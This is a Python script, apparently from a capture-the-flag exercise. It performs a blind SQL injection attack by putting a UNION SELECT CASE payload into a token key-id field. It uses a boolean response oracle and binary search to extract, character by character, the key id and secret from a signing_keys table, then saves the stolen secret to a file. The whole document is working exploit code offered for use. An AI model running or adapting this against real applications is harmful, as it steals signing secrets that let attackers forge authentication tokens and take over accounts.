import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S

def oracle(cond):
    for attempt in range(4):
        kid = f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
        st,b = S.raw_probe(kid)
        if st in (200,403):
            time.sleep(0.32)
            return st==200
        time.sleep(3)
    raise SystemExit(f"oracle failed for {cond}: {st} {b}")

def intval(expr, lo=0, hi=1000):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo

def extract(expr, label, lo=32, hi=126):
    L=intval(f"length(({expr}))",0,300)
    print(f"[{label}] len={L}", flush=True)
    out=[]
    for i in range(1,L+1):
        a,b=lo,hi
        while a<b:
            mid=(a+b)//2
            if oracle(f"unicode(substr(({expr}),{i},1))>{mid}"): a=mid+1
            else: b=mid
        out.append(chr(a))
        print(f"[{label}] {i}/{L}: {''.join(out)}", flush=True)
    return ''.join(out)

if __name__=="__main__":
    kid=extract("SELECT kid FROM signing_keys LIMIT 1","kid")
    print("KID =",repr(kid))
    sec=extract("SELECT secret FROM signing_keys LIMIT 1","secret",32,126)
    print("SECRET =",repr(sec))
    open('/home/thinh/ctf/bypassctf/scratch/72/signing_key.txt','w').write(sec+"\n")
